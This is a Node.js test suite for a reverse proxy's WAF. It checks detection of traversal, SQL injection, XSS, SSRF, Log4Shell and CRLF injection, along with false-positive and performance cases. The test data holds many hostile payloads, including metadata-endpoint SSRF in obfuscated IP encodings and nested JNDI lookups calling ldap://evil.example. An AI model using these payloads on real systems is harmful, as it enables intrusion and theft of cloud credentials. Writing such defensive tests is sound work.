'use strict';

const { test } = require('node:test');
const assert = require('node:assert/strict');
const { inspect, inspectHeaders } = require('../src/proxy/waf');
const { startApp, startUpstream, request, cfHeaders } = require('./helpers');

test('WAF blocks attacks, including double-encoded ones', () => {
    assert.equal(inspect('/x/../../etc/passwd'), 'traversal');
    assert.equal(inspect('/x/%252e%252e/secret'), 'traversal');
    assert.equal(inspect('/.env'), 'dotfile');
    assert.equal(inspect('/.env.local'), 'dotfile');
    assert.equal(inspect('/.git/config'), 'dotfile');
    assert.equal(inspect('/p?id=1%20UNION%20SELECT%20pass'), 'sqli');
    assert.equal(inspect("/p?id=1'%20or%20'1'='1"), 'sqli');
    assert.equal(inspect('/s?q=%3Cscript%3Ealert(1)'), 'xss');
    assert.equal(inspect('/a%00.php'), 'null-byte');
    assert.equal(inspect('/%E0%A4%A'), 'bad-encoding');
});

test('WAF does not flag normal URLs', () => {
    for (const url of [
        '/',
        '/docs/environment-variables',
        '/blog/the-union-of-select-teams',
        '/files/report..final.pdf',
        '/search?q=javascript+tutorial',
        '/api/items?select=name,price&from=2024',
        '/static/app.min.js',
        '/.well-known/acme-challenge/abc',
    ]) {
        assert.equal(inspect(url), null, url);
    }
});

test('wafMode monitor lets requests through; off disables checks', async () => {
    const up = await startUpstream((req, res) => res.end('ok'));
    for (const [mode, expected] of [['block', 403], ['monitor', 200], ['off', 200]]) {
        const ctx = await startApp({ config: { wafMode: mode }, vhosts: { 'a.test': String(up.port) } });
        try {
            const res = await request(ctx.ports.proxy, { path: '/app/.env', headers: cfHeaders('a.test') });
            assert.equal(res.status, expected, mode);
        } finally {
            await ctx.close();
        }
    }
    await up.close();
});

test('WAF: traversal in query values, stray % cannot skip the second decode', () => {
    assert.equal(inspect('/download?file=../../etc/hosts'), 'traversal');
    assert.equal(inspect('/x?a=1&f=..%2fsecret'), 'traversal');
    assert.equal(inspect('/x/%252e%252e%252f%25'), 'traversal');
    assert.equal(inspect('/search?q=100%25'), null);
});

test('WAF: long hostile URLs are rejected or scanned in linear time', () => {
    assert.equal(inspect('/' + 'a'.repeat(9000)), 'too-long');
    const hostile = [
        '/?q=' + 'select '.repeat(1100),
        '/?q=<svg' + ' x'.repeat(4000),
        "/?q='" + ' or 1'.repeat(1600),
        '/?q=union' + ' '.repeat(8000),
    ];
    for (const url of hostile) {
        const t = process.hrtime.bigint();
        inspect(url.slice(0, 8192));
        assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 50, url.slice(0, 20));
    }
});

test('WAF: padding and SQL comments do not hide a match', () => {
    assert.equal(inspect('/?id=1' + '%20'.repeat(50) + 'UNION' + '%20'.repeat(50) + 'SELECT%201'), 'sqli');
    assert.equal(inspect('/?id=1+UNION/**/SELECT+1'), 'sqli');
    assert.equal(inspect('/?id=1%20UNION/*x*/%20ALL/*y*/SELECT%201'), 'sqli');
    assert.equal(inspect('/?q=%3Cimg%20' + 'a'.repeat(300) + '%20onerror=alert(1)%3E'), 'xss');
    assert.equal(inspect('/?q=' + '/*'.repeat(3000)), null);
    assert.equal(inspect('/x/*/../*/etc/passwd'), 'traversal');
    assert.equal(inspect('/a/*/etc/passwd'), 'system-file');
});

test('WAF: SSRF to cloud metadata, in any IPv4 encoding', () => {
    for (const url of [
        '/fetch?url=http://169.254.169.254/latest/meta-data/',
        '/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest',
        '/fetch?url=http%253A%252F%252F169.254.169.254',
        '/fetch?url=http://2852039166/',
        '/fetch?url=http://0xa9fea9fe/',
        '/fetch?url=http://0xA9.0xFE.0xA9.0xFE/',
        '/fetch?url=http://0251.0376.0251.0376/',
        '/fetch?url=http://169.254.43518/',
        '/fetch?url=http://metadata.google.internal/computeMetadata/v1/',
        '/fetch?url=http://METADATA.GOOGLE.INTERNAL./',
        '/fetch?url=http://[fd00:ec2::254]/latest/meta-data/',
        '/fetch?url=http://[::ffff:169.254.169.254]/',
        '/fetch?url=http://100.100.100.200/latest/meta-data/',
        '/fetch?url=http://user:pw@169.254.169.254/',
        '/fetch?url=//169.254.169.254/',
        '/fetch?url=http:\\\\169.254.169.254\\',
        '/fetch?data={"u":"http://169.254.169.254/"}',
        '/proxy/http://169.254.169.254/latest',
        // OAuth redirect_uri may be loopback, never metadata.
        '/authorize?redirect_uri=http://169.254.169.254/',
    ]) {
        assert.equal(inspect(url), 'ssrf', url);
    }
});

test('WAF: SSRF to loopback in URL-valued query parameters', () => {
    for (const url of [
        '/fetch?url=http://localhost/admin',
        '/fetch?url=http://LOCALHOST:8080/',
        '/fetch?url=http://localhost./',
        '/fetch?url=http://app.localhost/',
        '/fetch?url=//localhost/',
        '/fetch?url=http://127.0.0.1/',
        '/fetch?url=https://127.1.2.3:8443/x',
        '/fetch?url=http://127.1/',
        '/fetch?url=http://2130706433/',
        '/fetch?url=http://0x7f000001/',
        '/fetch?url=http://0177.0.0.1/',
        '/fetch?url=http://0.0.0.0:6379/',
        '/fetch?url=http://0/',
        '/fetch?url=http://[::1]:8080/',
        '/fetch?url=http://[0:0:0:0:0:0:0:1]/',
        '/fetch?url=http://[::ffff:127.0.0.1]/',
        '/fetch?url=http://[::ffff:7f00:1]/',
        '/fetch?url=http://[::]/',
        '/fetch?url=gopher://127.0.0.1:6379/_SET',
        '/fetch?url=http://evil.example@127.0.0.1/',
        '/fetch?a=1&url=http%3A%2F%2F127.0.0.1%2F',
        '/fetch?http://127.0.0.1/',
        '/fetch?a=1&http://localhost/',
    ]) {
        assert.equal(inspect(url), 'ssrf', url);
    }
});

test('WAF: SSRF rule leaves normal URLs and the word localhost alone', () => {
    for (const url of [
        '/?q=localhost',
        '/docs/localhost-setup',
        '/?q=how+to+use+127.0.0.1',
        '/?server=localhost&db=app',
        '/?host=127.0.0.1',
        '/?q=see+http://localhost:3000+in+the+docs',
        '/?q=open%20http%3A%2F%2Flocalhost%3A3000%20to%20try',
        '/?next=https://example.com/a?b=c',
        '/?url=https://www.example.org/page',
        '/?url=http://localhost.example.com/',
        '/?url=http://127.0.0.1.nip.io/',
        '/?url=http://10.0.0.5/',
        '/?url=http://169.254.169.253/',
        '/?url=http://1.2.3.4.5/',
        '/?url=http://[2001:db8::1]/',
        '/?url=http://[::2]/',
        '/?v=1.0//127',
        '/a//b/127.0.0.1',
        // Native app OAuth redirects are loopback by spec (RFC 8252).
        '/authorize?client_id=x&redirect_uri=http://127.0.0.1:53682/callback',
        '/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A8085%2F&state=x',
        '/logout?post_logout_redirect_uri=http://localhost:3000/',
    ]) {
        assert.equal(inspect(url), null, url);
    }
});

test('WAF: Log4Shell lookups, including nested obfuscation and encodings', () => {
    for (const url of [
        '/?x=${jndi:ldap://evil.example/a}',
        '/${jndi:ldap://evil.example/a}',
        '/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D',
        '/?x=%2524%257Bjndi:rmi://evil.example/a%257D',
        '/?x=${JNDI:dns://evil.example}',
        '/?x=${${lower:j}ndi:ldap://evil.example/a}',
        '/?x=${${upper:J}${upper:N}${lower:D}${lower:I}:ldap://e/a}',
        '/?x=${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}',
        '/?x=${${::-j}ndi:ldap://evil.example/a}',
        '/?x=${j${env:NOPE:-n}di:ldap://evil.example/a}',
        '/?x=${${env:BAR:-j}ndi${env:BAR:-:}ldap://e/a}',
        "/?x=${${date:'j'}ndi:ldap://e/a}",
        '/?x=${${lower:${lower:j}}ndi:ldap://e/a}',
    ]) {
        assert.equal(inspect(url), 'log4shell', url);
    }
    for (const url of [
        '/?q={"name":"${user}","n":1}',
        '/?tpl=Hello%20${name}',
        '/?x=${env:HOME}',
        '/?q=jndi+lookup+docs',
        '/docs/log4j-jndi',
        '/?x=$%7Bnot-jndi%7D',
    ]) {
        assert.equal(inspect(url), null, url);
    }
});

test('WAF: Log4Shell in header values', () => {
    assert.equal(inspectHeaders({ 'user-agent': '${jndi:ldap://evil.example/a}' }), 'log4shell');
    assert.equal(inspectHeaders({ 'x-api-version': '${${lower:j}ndi:ldap://evil.example/a}' }), 'log4shell');
    assert.equal(inspectHeaders({ referer: 'https://a.example/?q=%24%7Bjndi:ldap://e/a%7D' }), 'log4shell');
    assert.equal(inspectHeaders({ 'x-forwarded-for': '%2524%257Bjndi:dns://e%257D' }), 'log4shell');
    assert.equal(inspectHeaders({ cookie: 'a=1; b=${${::-j}${::-n}${::-d}${::-i}:ldap://e/a}' }), 'log4shell');
    assert.equal(inspectHeaders({ 'x-list': ['ok', '${jndi:ldap://e/a}'] }), 'log4shell');
    const normal = { 'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0', cookie: 'p=%7B%22a%22%3A%22%24%7Bx%7D%22%7D', 'content-type': 'application/json' };
    assert.equal(inspectHeaders(normal), null);
    assert.equal(inspectHeaders({ 'x-template': '${name} ${env:HOME}' }), null);
    // SSRF and CRLF are not header rules: the Host header is never inspected.
    assert.equal(inspectHeaders({ host: 'localhost', referer: 'http://127.0.0.1:3000/' }), null);
    assert.equal(inspectHeaders(undefined), null);
});

test('WAF: CRLF injection in the path or into header lines from the query', () => {
    for (const url of [
        '/a%0d%0aSet-Cookie:%20sid=evil',
        '/a%0aX-Injected:1',
        '/a%0d',
        '/a%250d%250aSet-Cookie:%20sid=evil',
        '/redirect?to=/x%0d%0aSet-Cookie:%20sid=evil',
        '/redirect?to=/x%0aLocation:%20https://evil.example',
        '/r?to=x%250d%250aSet-Cookie:sid=evil',
        '/r?to=x%0d%0a%20Content-Type:%20text/html',
        '/r?to=x%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK',
        '/r?to=x%0d%0aAccess-Control-Allow-Origin:%20*',
    ]) {
        assert.equal(inspect(url), 'crlf', url);
    }
    for (const url of [
        // A GET form with a multi-line text field.
        '/contact?message=Hello%0D%0AThanks%20for%20the%20help',
        '/contact?message=Line%201%0ALine%202%0A%0ARegards',
        '/contact?message=Note:%20see%0Aattached',
        '/search?q=a%0Ab',
    ]) {
        assert.equal(inspect(url), null, url);
    }
});

test('WAF: new rules stay linear on hostile input', () => {
    const hostile = [
        '/?q=' + '${'.repeat(4000),
        '/?q=' + '${a}'.repeat(2000),
        '/?q=' + '${'.repeat(2000) + 'a' + '}'.repeat(2000),
        '/?q=' + '${::-'.repeat(1600),
        '/?a=' + '//'.repeat(4000),
        '/?a=' + '=//a@'.repeat(1600),
        '/?a=' + 'http:'.repeat(1600),
        '/?a=//' + 'a'.repeat(8000),
        '/?a=//[' + ':'.repeat(8000),
        '/?a=' + '&b=//127.0.0.2'.repeat(500),
        '/?a=' + '%0a%20'.repeat(1300),
    ];
    for (const url of hostile) {
        const t = process.hrtime.bigint();
        inspect(url.slice(0, 8192));
        inspectHeaders({ 'user-agent': url.slice(4, 8192) });
        assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 50, url.slice(0, 20));
    }
});

test('WAF: Log4Shell in a header is blocked by the proxy, passed in monitor mode', async () => {
    const up = await startUpstream((req, res) => res.end('ok'));
    for (const [mode, expected] of [['block', 403], ['monitor', 200], ['off', 200]]) {
        const ctx = await startApp({ config: { wafMode: mode }, vhosts: { 'a.test': String(up.port) } });
        try {
            const headers = { ...cfHeaders('a.test'), 'x-api-version': '${${lower:j}ndi:ldap://evil.example/a}' };
            const res = await request(ctx.ports.proxy, { path: '/', headers });
            assert.equal(res.status, expected, mode);
            const ok = await request(ctx.ports.proxy, { path: '/?q=localhost', headers: cfHeaders('a.test') });
            assert.equal(ok.status, 200, mode);
        } finally {
            await ctx.close();
        }
    }
    await up.close();
});

// Review fixes: bypasses that URL parsers still read as the target host, and
// false positives on real sites (redirect parameters, multi-line text).
test('WAF: SSRF without slashes, leading spaces, deep Log4Shell nesting; no false positives', () => {
    for (const [url, rule] of [
        ['/?url=http:169.254.169.254/latest', 'ssrf'],
        ['/?url=http:/169.254.169.254/', 'ssrf'],
        ['/?url=https:\\169.254.169.254/', 'ssrf'],
        ['/?url=%20http://127.0.0.1/', 'ssrf'],
        ['/?url=%09%20//localhost/', 'ssrf'],
        ['/?x=${' + '${::-'.repeat(11) + 'j' + '}'.repeat(11) + 'ndi:ldap://e/a}', 'log4shell'],
        ['/r?to=x%0d%0aLocation:%20https://evil.example', 'crlf'],
        ['/r?to=x%0d%0aLocation:/evil', 'crlf'],
    ]) {
        assert.equal(inspect(url), rule, url);
    }
    for (const url of [
        '/login?return_to=http://localhost:3000/',
        '/?returnUrl=http://localhost/',
        '/?next=http://localhost:3000/dash',
        '/?continue=http%3A%2F%2F127.0.0.1%3A8080%2F',
        '/contact?message=Hi%0ALocation:%20Istanbul',
        '/?m=x%0AHTTP/2%20is%20slow',
        '/?q=note:169.254.169.254',
        '/?a=http://example.com/x?b=1',
    ]) {
        assert.equal(inspect(url), null, url);
    }
    // Only whole redirect names: server-fetched names and look-alikes stay blocked.
    for (const url of ['/?callback=http://127.0.0.1:5173/', '/cas?service=http://localhost/', '/?fetchnext=http://127.0.0.1/', '/?imagereturnurl=http://localhost/']) assert.equal(inspect(url), 'ssrf', url);
    // Metadata stays blocked in a redirect parameter.
    assert.equal(inspect('/login?return_to=http://169.254.169.254/'), 'ssrf');
});
